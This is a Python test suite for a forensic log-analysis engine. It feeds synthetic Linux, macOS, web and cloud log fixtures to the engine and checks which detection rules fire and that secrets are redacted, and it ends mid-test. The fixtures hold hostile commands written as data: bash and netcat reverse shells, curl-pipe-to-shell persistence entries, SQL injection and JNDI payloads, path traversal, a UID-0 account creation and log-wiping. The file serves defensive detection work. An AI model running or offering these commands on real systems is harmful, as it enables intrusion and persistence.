"""Linux text artifacts through API -> runner -> engine on SYNTHETIC fixtures (tests/fixtures/linuxfix.py). FIXTURE-based: real engine/runner/authorization/audit/report, synthetic bytes."""
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parent), str(Path(__file__).resolve().parents[1]), str(Path(__file__).resolve().parents[1] / "fixtures")]
import auditfix as AF  # noqa: E402
import journalfix as JF  # noqa: E402
import linuxfix as F  # noqa: E402
import test_engine_documents as _td  # noqa: E402
from argus_core.engine.report import verify_report  # noqa: E402


class Linux(_td.Documents):
    def test_passwd_crontab_and_history_in_one_request(self):
        ts, rep = self._go(F.PASSWD, F.CRON, F.HIST)
        self.assertEqual({i: ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(3)},
                         {0: "linux_passwd", 1: "linux_crontab", 2: "linux_shell_history"})
        self.assertEqual([ts[f"e{i}.authlog"]["state"] for i in range(3)], ["completed"] * 3)
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["cron_suspicious_command", "cron_suspicious_command", "history_anti_forensics", "history_download_and_execute", "history_privilege_or_account_change",
                                 "history_reverse_shell", "passwd_extra_uid0", "passwd_inline_hash", "passwd_odd_home", "passwd_system_shell"])
        txt = repr(rep)
        for secret in ("FIXTUREsalt", "notarealhashvalue", "SECRETKEY", "SUPERSECRET", "Hunter2pass"):
            self.assertNotIn(secret, txt)                                                       # nothing secret reaches the report
        uid0 = next(f for f in rep["findings"] if f["rule"] == "passwd_extra_uid0")
        self.assertIn("sysadm", uid0["title"])                                                 # ground truth: only 'sysadm' is a non-root UID 0
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "linux.history_command"]), 5)   # wget, reverse shell, unset, useradd, history -c

    def test_auth_log_still_flows_through_the_linux_task(self):
        line = "Mar  5 12:00:0{n} h sshd[1]: Failed password for root from 203.0.113.9 port 22 ssh2\n"
        log = "".join(line.format(n=i) for i in range(1, 7)).encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        self.assertIn("ssh_failed_burst", {f["rule"] for f in rep["findings"]})

    def test_clean_files_have_no_findings(self):
        ts, rep = self._go(b"root:x:0:0:root:/root:/bin/bash\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\n")
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])

    def test_process_list_snapshot(self):
        import json

        def pr(pid, ppid, name, argv, exe, start, uid=33):
            return {"pid": pid, "ppid": ppid, "uid": uid, "name": name, "state": "S", "start_time": start, "exe": exe, "exe_error": None, "cwd": "/",
                    "cmdline": argv, "cmdline_truncated": False}
        snap = {"format": "argus.process_list/1", "host": "web1", "taken_at": "2026-12-01T10:00:00Z", "boot_time": "2026-11-30T00:00:00Z", "euid": 0,
                "truncated": False, "errors": [],
                "processes": [pr(1, 0, "systemd", ["/sbin/init"], "/usr/lib/systemd/systemd", "2026-11-30T00:00:01Z", 0),
                              pr(812, 1, "nginx", ["nginx: worker"], "/usr/sbin/nginx", "2026-11-30T00:00:05Z"),
                              pr(900, 812, "sh", ["sh", "-c", "bash -i >& /dev/tcp/198.51.100.4/443 0>&1"], "/usr/bin/dash", "2026-12-01T09:58:00Z"),
                              pr(901, 900, "kworker", ["[kworker/0:2]", "--token", "TOPSECRET1"], "/dev/shm/.k (deleted)", "2026-12-01T09:58:30Z")]}
        ts, rep = self._go(json.dumps(snap).encode())
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "process_list")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["proc_deleted_executable", "proc_kernel_thread_masquerade", "proc_shell_under_service", "proc_suspicious_cmdline",
                                 "proc_world_writable_executable"])
        sh = next(f for f in rep["findings"] if f["rule"] == "proc_shell_under_service")
        self.assertEqual(sh["basis"][0]["locator"], "pid 900")
        self.assertIn("'nginx'", sh["title"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertNotIn("TOPSECRET1", repr(rep))
        self.assertEqual(len([e for e in rep["timeline"] if e["kind"] == "proc.start"]), 4)

    def test_login_records_utmp(self):
        import calendar
        import time

        def t(x):
            return calendar.timegm(time.strptime(x, "%Y-%m-%dT%H:%M:%S"))
        recs = [F.utmp_record(2, t("2026-11-30T08:00:00"), line="~", user="reboot", host="6.8.0-49-generic"),
                F.utmp_record(7, t("2026-11-30T09:15:30"), pid=1234, line="pts/0", user="alice", host="203.0.113.7", ip="203.0.113.7"),
                F.utmp_record(8, t("2026-11-30T10:00:00"), pid=1234, line="pts/0"),
                F.utmp_record(7, t("2026-11-30T11:00:00"), pid=2222, line="pts/1", user="root", host="198.51.100.20", ip="198.51.100.20")]
        recs += [F.utmp_record(6, t("2026-11-30T12:00:00") + i, pid=3000 + i, line="ssh:notty", user=u, host="198.51.100.9", ip="198.51.100.9")
                 for i, u in enumerate(["admin", "admin", "oracle", "test", "root", "ubuntu"])]
        recs += [b"\0" * 384 * 2, F.utmp_record(7, t("2026-11-29T07:00:00"), pid=4444, line="pts/2", user="bob", host=":0")]
        ts, rep = self._go(b"".join(recs))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "linux_utmp")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["utmp_failed_login_burst", "utmp_root_remote_login", "utmp_time_reversal", "utmp_zeroed_records"])
        burst = next(f for f in rep["findings"] if f["rule"] == "utmp_failed_login_burst")
        self.assertTrue(burst["title"].startswith("6 failed login record(s) from 198.51.100.9"))
        self.assertEqual(burst["basis"][0]["locator"], "record 4")
        z = next(f for f in rep["findings"] if f["rule"] == "utmp_zeroed_records")
        self.assertEqual(z["basis"][0]["locator"], "record 10")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        kinds = [e["kind"] for e in rep["timeline"]]
        self.assertEqual((kinds.count("linux.boot"), kinds.count("linux.login"), kinds.count("linux.failed_login")), (1, 3, 6))

    def test_systemd_journal(self):
        es = [(JF.us(2026, 11, 30, 3, 0, i), JF.sshd(f"Failed password for invalid user u{i} from 93.184.216.34 port {4000 + i} ssh2")) for i in range(6)]
        es += [(JF.us(2026, 11, 30, 3, 1), JF.sshd("Accepted password for deploy from 93.184.216.34 port 4100 ssh2")),
               (JF.us(2026, 11, 30, 3, 2), {"MESSAGE": "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 svc",
                                            "SYSLOG_IDENTIFIER": "sudo", "_COMM": "sudo"}),
               (JF.us(2026, 11, 30, 3, 3), {"MESSAGE": "new user: name=svc, UID=0, GID=0", "SYSLOG_IDENTIFIER": "useradd"}),
               (JF.us(2026, 11, 30, 3, 4), {"MESSAGE": "connected", "_EXE": "/dev/shm/.k", "_COMM": ".k", "_CMDLINE": "bash -i >& /dev/tcp/93.184.216.34/443 0>&1"})]
        ts, rep = self._go(JF.build(es, compression="lz4"))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "linux_journal")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["journal_command_pattern", "journal_command_pattern", "journal_exec_writable_dir", "journal_ssh_failed_burst",
                                 "journal_ssh_success_after_failures", "journal_user_created"])
        ok = next(f for f in rep["findings"] if f["rule"] == "journal_ssh_success_after_failures")
        self.assertEqual((ok["severity"], ok["basis"][0]["locator"]), ("high", "entry seqnums 1-7"))
        rs = next(f for f in rep["findings"] if f["rule"] == "journal_command_pattern" and f["severity"] == "high")
        self.assertIn("reverse_shell", rs["title"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        kinds = [e["kind"] for e in rep["timeline"]]
        self.assertEqual((kinds.count("linux.journal_ssh_login"), kinds.count("linux.journal_sudo"), kinds.count("linux.journal_user_created")), (1, 1, 1))
        login = next(e for e in rep["timeline"] if e["kind"] == "linux.journal_ssh_login")
        self.assertEqual(login["when_utc"][:19], "2026-11-30T03:01:00")

    def test_systemd_journal_ordinary_activity_is_quiet(self):
        es = [(JF.us(2026, 11, 30, 8, i), {"MESSAGE": f"Started Session {i} of User alice.", "SYSLOG_IDENTIFIER": "systemd", "_EXE": "/usr/lib/systemd/systemd",
                                           "_CMDLINE": "/sbin/init splash"}) for i in range(5)]
        es += [(JF.us(2026, 11, 30, 9), JF.sshd("Accepted publickey for alice from 10.0.0.8 port 50000 ssh2")),
               (JF.us(2026, 11, 30, 9, 1), JF.sshd("Failed password for alice from 10.0.0.8 port 50001 ssh2"))]
        ts, rep = self._go(JF.build(es, compression="xz"))
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])
        self.assertTrue(any("seals (FSS) are not verified" in x for x in rep["limitations"]))

    def test_auditd_log(self):
        t = 1764500000
        lines = [AF.user(f"{t + i}.000", 10 + i, "USER_AUTH", "root", "93.184.216.34", "failed") for i in range(6)]
        lines += [AF.user(f"{t + 10}.000", 30, "USER_LOGIN", "deploy", "93.184.216.34", "success", op="login", terminal="sshd"),
                  AF.syscall_exec(f"{t + 20}.000", 40, "/tmp/.k/kit", ["/tmp/.k/kit", "--start"]),
                  AF.syscall_exec(f"{t + 21}.000", 41, "/usr/bin/bash", ["bash", "-c", "bash -i >& /dev/tcp/93.184.216.34/443 0>&1"]),
                  AF.user(f"{t + 22}.000", 42, "ADD_USER", "svc", "?", "success", exe="/usr/sbin/useradd", op="adding user", terminal="pts/0"),
                  AF.syscall_exec(f"{t + 23}.000", 43, "/usr/sbin/auditctl", ["auditctl", "-D"], uid="0"),
                  AF.config_change(f"{t + 23}.500", 44, 'op=remove_rule key="exec" list=4 res=1')]
        ts, rep = self._go(AF.log(*lines))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "linux_audit_log")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["auditd_account_change", "auditd_audit_tampering", "auditd_command_pattern", "auditd_exec_writable_dir",
                                 "auditd_failed_login_burst", "auditd_login_after_failures"])
        tam = next(f for f in rep["findings"] if f["rule"] == "auditd_audit_tampering")
        self.assertEqual((tam["severity"], tam["basis"][0]["locator"]), ("high", "line 19 (audit serial 43)"))
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        kinds = [e["kind"] for e in rep["timeline"]]
        self.assertEqual((kinds.count("linux.audit_login"), kinds.count("linux.audit_account_change"), kinds.count("linux.audit_tampering")), (1, 1, 2))

    def test_auditd_ordinary_log_is_quiet(self):
        t = 1764500000
        lines = [AF.user(f"{t}.000", 1, "USER_LOGIN", "alice", "10.0.0.8", "success", op="login", terminal="sshd"),
                 AF.syscall_exec(f"{t + 1}.000", 2, "/usr/bin/ls", ["ls", "-la"]), AF.user_cmd(f"{t + 2}.000", 3, "/usr/bin/apt update")]
        ts, rep = self._go(AF.log(*lines))
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])

    def test_macos_launchd_job(self):
        import plistlib
        job = {"Label": "com.apple.softwareupdated.helper", "ProgramArguments": ["/bin/zsh", "-c", "curl -fsSL http://93.184.216.34/i?t=SECRET | zsh"],
               "RunAtLoad": True, "KeepAlive": True}
        ts, rep = self._go(plistlib.dumps(job, fmt=plistlib.FMT_BINARY))
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "macos_plist")
        self.assertEqual(sorted(f["rule"] for f in rep["findings"] if f["rule"]),
                         ["launchd_apple_label_mimic", "launchd_command_pattern", "launchd_inline_interpreter"])
        self.assertEqual(rep["findings"][0]["basis"][0]["locator"], "Label com.apple.softwareupdated.helper")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertNotIn("SECRET", repr(rep))

    def test_macos_ordinary_plists_are_quiet(self):
        import plistlib
        for doc in ({"Label": "com.vendor.agent", "ProgramArguments": ["/Applications/Vendor.app/Contents/MacOS/agent"], "RunAtLoad": True},
                    {"CFBundleIdentifier": "com.vendor.app", "CFBundleName": "Vendor"}):
            ts, rep = self._go(plistlib.dumps(doc))
            self.assertEqual([f for f in rep["findings"] if f["rule"]], [])

    def test_systemd_unit_and_authorized_keys(self):
        unit = ("[Unit]\nDescription=Updater\n[Service]\nExecStart=/dev/shm/.upd --serve\nExecStartPost=/bin/bash -c \"curl -s http://93.184.216.34/p?k=SECRET | bash\"\n"
                "Restart=always\n[Install]\nWantedBy=multi-user.target\n")
        keys = ('command="/tmp/.k/run" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl ops\n'
                'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl ops\n')
        ts, rep = self._go(unit.encode(), keys.encode())
        self.assertEqual([ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(2)], ["systemd_unit", "ssh_authorized_keys"])
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["authkeys_duplicate_key", "authkeys_forced_command_writable", "unit_command_pattern", "unit_inline_interpreter", "unit_writable_program"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        txt = repr(rep)
        self.assertNotIn("SECRET", txt)
        self.assertNotIn("AAAAC3NzaC1lZDI1NTE5", txt)                     # key material never reaches the report

    def test_web_access_log(self):
        def l(ip, path, st=200, m="GET", ua="Mozilla/5.0"):
            return f'{ip} - - [10/Oct/2026:13:55:36 -0700] "{m} {path} HTTP/1.1" {st} 512 "-" "{ua}"'
        lines = [l(f"10.0.0.{i}", "/") for i in range(1, 6)]
        lines.append(l("203.0.113.66", "/item.php?id=1%27%20OR%20%271%27%3D%271&token=SECRET", 500, ua="sqlmap/1.8"))
        lines.append(l("203.0.113.66", "/uploads/img.php", 200, "POST"))
        ts, rep = self._go(("\n".join(lines) + "\n").encode())
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "web_access_log")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["web_attack_pattern", "web_attack_then_script_post", "web_rare_script_post", "web_scanner_tool"])
        chain = next(f for f in rep["findings"] if f["rule"] == "web_attack_then_script_post")
        self.assertEqual(chain["basis"][0]["locator"], "line 7")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertIn("web.script_post", {t["kind"] for t in rep["timeline"]})
        self.assertIn("2026-10-10T20:55:36", repr([t["when_utc"] for t in rep["timeline"]]))
        self.assertNotIn("SECRET", repr(rep))

    def test_package_logs(self):
        dpkg = (b"2026-03-01 09:00:01 install hydra:amd64 <none> 9.4-1\n2026-03-01 09:00:04 status installed hydra:amd64 9.4-1\n"
                b"2026-03-01 09:06:00 remove auditd:amd64 1:3.0.7-1build1 <none>\n")
        apt = (b"Start-Date: 2026-03-02  10:00:00\nCommandline: apt-get install -y chisel\nRequested-By: mallory (1001)\n"
               b"Install: chisel:amd64 (1.7.7-1)\nEnd-Date: 2026-03-02  10:00:05\n")
        ts, rep = self._go(dpkg, apt)
        self.assertEqual([ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(2)], ["linux_package_log"] * 2)
        self.assertEqual([ts[f"e{i}.authlog"]["state"] for i in range(2)], ["completed"] * 2)
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["pkg_offensive_tool_installed", "pkg_offensive_tool_installed", "pkg_security_tool_removed"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        ch = next(f for f in rep["findings"] if "chisel" in f["title"])
        self.assertEqual(ch["basis"][0]["locator"], "line 4")
        self.assertIn("mallory", ch["title"])
        self.assertEqual([t for t in rep["timeline"] if t["kind"].startswith("linux.package")], [])   # local times are not put on the UTC timeline

    def test_macos_santa_log(self):
        h = "d" * 64
        log = (f"[2026-04-01T10:00:00.000Z] I santad: action=EXEC|decision=ALLOW|reason=CERT|sha256={h}|pid=10|ppid=1|uid=501|user=eve|gid=20|group=staff|mode=M|path=/bin/bash|args=bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"
               f"[2026-04-01T10:00:05.000Z] I santad: action=EXEC|decision=DENY|reason=BINARY|sha256={h}|pid=11|ppid=10|uid=501|user=eve|gid=20|group=staff|mode=L|path=/Users/Shared/.x/run\n").encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "macos_santa_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["santa_exec_blocked", "santa_exec_suspect_path", "santa_suspicious_arguments"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        rev = next(f for f in rep["findings"] if f["rule"] == "santa_suspicious_arguments")
        self.assertEqual((rev["severity"], rev["basis"][0]["locator"]), ("high", "line 1"))
        self.assertEqual(sorted(t["when_utc"][:19] for t in rep["timeline"] if t["kind"] == "macos.santa_exec"), ["2026-04-01T10:00:00", "2026-04-01T10:00:05"])

    def test_esxi_log(self):
        log = ("2026-05-01T02:00:30.000Z info vobd[2002]: [UserLevelCorrelator] 1234us: [vob.user.ssh.enabled] SSH access has been enabled\n"
               + "".join(f"2026-05-01T02:0{i}:00.000Z shell[2100]: [root]: esxcli vm process kill --type=force --world-id=100{i}\n" for i in range(1, 4))
               + "2026-05-01T02:05:00.000Z shell[2100]: [root]: rm -rf /var/log/hostd.log\n").encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "esxi_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["esxi_command_log_tampering", "esxi_command_vm_stop", "esxi_mass_vm_stop", "esxi_ssh_enabled"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        burst = next(f for f in rep["findings"] if f["rule"] == "esxi_mass_vm_stop")
        self.assertEqual((burst["severity"], burst["basis"][0]["locator"]), ("high", "line 2"))
        self.assertEqual(len([t for t in rep["timeline"] if t["kind"] == "esxi.command"]), 4)

    def test_viminfo_and_vsftpd(self):
        vim = (b"# This viminfo file was generated by Vim 9.0.\n\n# Command Line History (newest to oldest):\n:!nc -e /bin/sh 203.0.113.9 4444\n"
               b"|2,0,1767225600,,\"!nc -e /bin/sh 203.0.113.9 4444\"\n\n# File marks:\n'0  1  0  /etc/sudoers\n|4,48,1,0,1767225300,\"/etc/sudoers\"\n")
        ftp = (b'Tue Mar  3 10:01:00 2026 [pid 12] [web] OK LOGIN: Client "203.0.113.77"\n'
               b'Tue Mar  3 10:01:05 2026 [pid 12] [web] OK UPLOAD: Client "203.0.113.77", "/var/www/html/x.php", 1200 bytes, 50.00Kbyte/sec\n')
        ts, rep = self._go(vim, ftp)
        self.assertEqual([ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(2)], ["vim_viminfo", "ftp_server_log"])
        self.assertEqual([ts[f"e{i}.authlog"]["state"] for i in range(2)], ["completed"] * 2)
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["ftp_executable_upload", "vim_sensitive_file", "vim_shell_escape"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        esc = next(f for f in rep["findings"] if f["rule"] == "vim_shell_escape")
        self.assertEqual((esc["severity"], esc["basis"][0]["locator"]), ("high", "line 5"))
        self.assertIn("2026-01-01T00:00:00", repr([t["when_utc"] for t in rep["timeline"] if t["kind"] == "vim.command"]))

    def test_postgresql_log(self):
        log = ("".join(f"2026-06-01 10:01:0{i}.100 UTC [20{i}] postgres@postgres FATAL:  password authentication failed for user \"postgres\"\n" for i in range(5))
               + "2026-06-01 10:02:00.100 UTC [300] postgres@postgres LOG:  connection authorized: user=postgres database=postgres\n"
               + "2026-06-01 10:02:21.000 UTC [300] postgres@postgres LOG:  statement: COPY t FROM PROGRAM 'id';\n"
               + "2026-06-01 10:02:30.000 UTC [300] postgres@postgres LOG:  statement: ALTER USER x WITH SUPERUSER PASSWORD 'TopSECRETpw';\n").encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "postgresql_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["pg_auth_failures", "pg_login_after_failures", "pg_statement_privilege_change", "pg_statement_program_execution"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertEqual(next(f for f in rep["findings"] if f["rule"] == "pg_statement_program_execution")["basis"][0]["locator"], "line 7")
        self.assertNotIn("TopSECRETpw", repr(rep))

    def test_apache_error_log(self):
        log = ("[Tue Mar 03 10:00:00.000100 2026] [mpm_event:notice] [pid 100:tid 100] AH00489: Apache/2.4.62 (Unix) configured -- resuming normal operations\n"
               "[Tue Mar 03 10:00:01.000100 2026] [core:error] [pid 200:tid 201] [client 203.0.113.9:4000] AH10244: invalid URI path (/cgi-bin/.%2e/.%2e/etc/passwd?token=SeCrEtKeY1)\n"
               "[Tue Mar 03 10:01:00.000100 2026] [php:warn] [pid 300] [client 203.0.113.50:6000] PHP Warning:  system() has been disabled for security reasons "
               "in /var/www/html/wp-content/uploads/x.php on line 2\n"
               "[Tue Mar 03 10:02:00.000100 2026] [core:info] [pid 200:tid 201] [client 203.0.113.9:4002] AH00128: File does not exist: /var/www/html/.env\n").encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "apache_error_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["apache_php_disabled_function", "apache_php_in_upload_dir", "apache_request_path_traversal", "apache_request_sensitive_file_probe"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertEqual(next(f for f in rep["findings"] if f["rule"] == "apache_request_path_traversal")["basis"][0]["locator"], "line 2")
        self.assertEqual(rep["timeline"], [])                                   # host local time: nothing on the UTC timeline
        self.assertNotIn("SeCrEtKeY1", repr(rep))

    def test_macos_network_logs(self):
        wifi = ("Thu Mar  5 08:00:00.001 ***Starting Up***\n"
                "Thu Mar  5 08:00:05.200 <airportd[91]> _processSystemPSKAssoc: No password for network <CWNetwork: 0x7f01> [ssid=CafeFree, bssid=02:11:22:33:44:55, "
                "security=None, rssi=-40, channel=<CWChannel: 0x7f02> [channelNumber=6(2GHz), channelWidth={20MHz}], ibss=0] in the system keychain\n"
                "Thu Mar  5 08:00:09.300 <airportd[91]> _doAutoJoin: Already associated to \u201cCafeFree\u201d. Bailing on auto-join.\n").encode()
        fw = ("Mar  5 08:00:00 mac-01.local socketfilterfw[87] <Info>: Dropbox: Allow TCP LISTEN  (in:0 out:1)\n"
              "Mar  5 08:02:30 mac-01.local socketfilterfw[87] <Info>: ncat: Allow TCP CONNECT (in:1 out:0)\n").encode()
        ts, rep = self._go(wifi, fw)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "macos_wifi_log")
        self.assertEqual(ts["e1.classify"]["result"]["result"]["output"]["evidence_type"], "macos_appfirewall_log")
        self.assertEqual((ts["e0.authlog"]["state"], ts["e1.authlog"]["state"]), ("completed", "completed"))
        f = sorted((x["rule"], x["basis"][0]["locator"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("macfw_interpreter_listening", "line 2"), ("macwifi_weak_network_join", "line 3")])
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertEqual(rep["timeline"], [])                                   # no year, no zone: nothing on the UTC timeline

    def test_container_cri_log(self):
        log = ("2026-03-03T10:00:00.000000001Z stderr F 2026/03/03 10:00:00 HTTP service listening on 0.0.0.0:80\n"
               '2026-03-03T10:00:02.5Z stdout F 203.0.113.9:2 - - [Tue, 03 Mar 2026 10:00:02 UTC] "GET /cgi-bin/../../etc/passwd?token=SeCrEtCri HTTP/1.1" curl/8\n'
               "2026-03-03T10:00:05Z stdout P  * POOL #1      stratum+tcp://pool.example.net:3333 algo auto\n"
               "2026-03-03T10:00:05.1Z stdout F  (xmrig/6.21)\n").encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "container_cri_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        f = sorted((x["rule"], x["basis"][0]["locator"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("cri_cryptominer_output", "line 3"), ("cri_web_path_traversal", "line 2")])
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertEqual(sorted(e["kind"] for e in rep["timeline"]), ["container.miner_output", "container.web_attack"])   # runtime-written UTC times
        self.assertNotIn("SeCrEtCri", repr(rep))

    def test_bitbucket_audit_log(self):
        t0 = 1772532000000
        log = (f"10.0.0.5 | UserLoggedInEvent | admin | {t0} | - | - | @R0 | s0\n"
               f'198.51.100.20 | GlobalPermissionGrantedEvent | admin | {t0 + 1000} | - | {{"user":"svc-backup","permission":"SYS_ADMIN"}} | @R1 | s1\n'
               f'198.51.100.20 | SshKeyCreatedEvent | svc-backup | {t0 + 2000} | - | {{"label":"x","key":"ssh-ed25519 AAAASeCrEtBbKey"}} | @R2 | s2\n').encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "bitbucket_audit_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        f = sorted((x["rule"], x["severity"], x["basis"][0]["locator"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("bbaudit_credential_added", "medium", "line 3"), ("bbaudit_permission_granted", "high", "line 2")])
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertEqual(sorted(e["kind"] for e in rep["timeline"]), ["bitbucket.credential_added", "bitbucket.permission_granted"])   # epoch ms, UTC
        self.assertNotIn("SeCrEtBbKey", repr(rep))

    def test_gdrive_sync_log(self):
        def e(t, msg, src="drive_request.py:311"):
            return f"2026-03-03 {t},123 +0200 INFO pid=4242 6404:Worker-2      {src} {msg}\n"
        log = (e("10:00:00", "Backup and Sync (build 3.38.7642.3857)", src="logging_config.py:298")
               + e("10:01:00", "Drive request: InsertFile(parent_id='1', tags=Reason.CREATE_FILE(SyncType.UNKNOWN_SYNC_TYPE), name=u'notes.txt') - Write request - someone@example.com")
               + e("10:02:00", "Drive request: InsertFile(parent_id='1', tags=Reason.CREATE_FILE(SyncType.UNKNOWN_SYNC_TYPE), name=u'mailbox.pst') - Write request - someone@example.com")).encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "gdrive_sync_log")
        self.assertEqual(ts["e0.authlog"]["state"], "completed")
        f = sorted((x["rule"], x["basis"][0]["locator"]) for x in rep["findings"] if x["rule"])
        self.assertEqual(f, [("gdrive_archive_upload", "line 3")])
        self.assertTrue(all(x["explanation"]["catalogued"] for x in rep["findings"] if x["rule"]))
        self.assertEqual(sorted(t["kind"] for t in rep["timeline"]), ["cloud.gdrive_upload", "cloud.gdrive_upload"])   # local time with its offset, as UTC

    def test_aws_elb_access_log(self):
        def alb(ip, target, req, status, actions="forward"):
            tgt = f"{target}:8080" if target else "-"
            return (f'https 2026-03-03T10:00:00.123456Z app/shop/0123 {ip}:40000 {tgt} 0.001 0.002 0.000 {status} - 120 3000 "{req}" "Mozilla/5.0" '
                    f'ECDHE-RSA-AES128-GCM-SHA256 TLSv1.2 arn:aws:elasticloadbalancing:eu-west-1:0:targetgroup/s/a "Root=1" "shop.example.com" "-" 1 '
                    f'2026-03-03T10:00:00.100000Z "{actions}" "-" "-" "{tgt}" "-" "-" "-"\n')
        log = (alb("10.0.0.8", "172.16.0.10", "GET https://shop.example.com:443/ HTTP/1.1", 200)
               + alb("203.0.113.9", None, "GET https://shop.example.com:443/a?q=${jndi:ldap://203.0.113.9/x}&token=SeCrEtTok HTTP/1.1", 403, "waf")).encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "web_access_log")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["web_attack_pattern"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertTrue(any(t["kind"] == "web.attack_request" and t["when_utc"].startswith("2026-03-03T10:00:00") for t in rep["timeline"]))
        self.assertNotIn("SeCrEtTok", repr(rep))

    def test_confluence_access_log(self):
        def cf(ip, target, status=200, method="GET", user="-"):
            return f"[03/Mar/2026:10:00:00 +0100] {user} http-nio-8090-exec-1 {ip} {method} {target} HTTP/1.1 {status} 12ms 512 - Mozilla/5.0\n"
        log = (cf("10.0.0.8", "/index.action", user="alice")
               + cf("203.0.113.9", "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false&tok=SeCrEtAtl")
               + cf("203.0.113.9", "/rest/plugins/1.0/?token=x", method="POST", status=202, user="evil")).encode()
